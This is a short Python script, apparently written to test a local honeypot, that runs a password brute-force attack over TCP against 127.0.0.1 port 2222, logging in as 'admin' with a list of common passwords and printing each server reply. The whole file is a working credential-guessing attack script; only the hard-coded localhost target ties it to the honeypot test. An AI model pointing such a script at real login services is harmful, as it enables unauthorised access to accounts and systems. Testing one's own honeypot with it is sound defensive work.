import socket
import time

IP = "127.0.0.1"
PORT = 2222

password_list = ["123456", "password", "admin", "letmein", "password123", "qwerty", "welcome","aravind","Dharun"]

def brute_force_attack():
    print("🔓 Starting Brute Force Attack on Honeypot...\n")

    for password in password_list:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((IP, PORT))
            banner = sock.recv(1024).decode()
            if "credentials" in banner.lower():
                print("Banner received.")
            username_prompt = sock.recv(1024).decode()
            if "username" in username_prompt.lower():
                sock.sendall(b"admin\n")
            password_prompt = sock.recv(1024).decode()
            if "password" in password_prompt.lower():
                sock.sendall((password + "\n").encode())

            
            response = sock.recv(1024).decode()
            print(f"Attempted password: {password} | Server said: {response.strip()}")

            sock.close()
            time.sleep(1)  
        except Exception as e:
            print(f"Connection failed: {e}")
            break

brute_force_attack()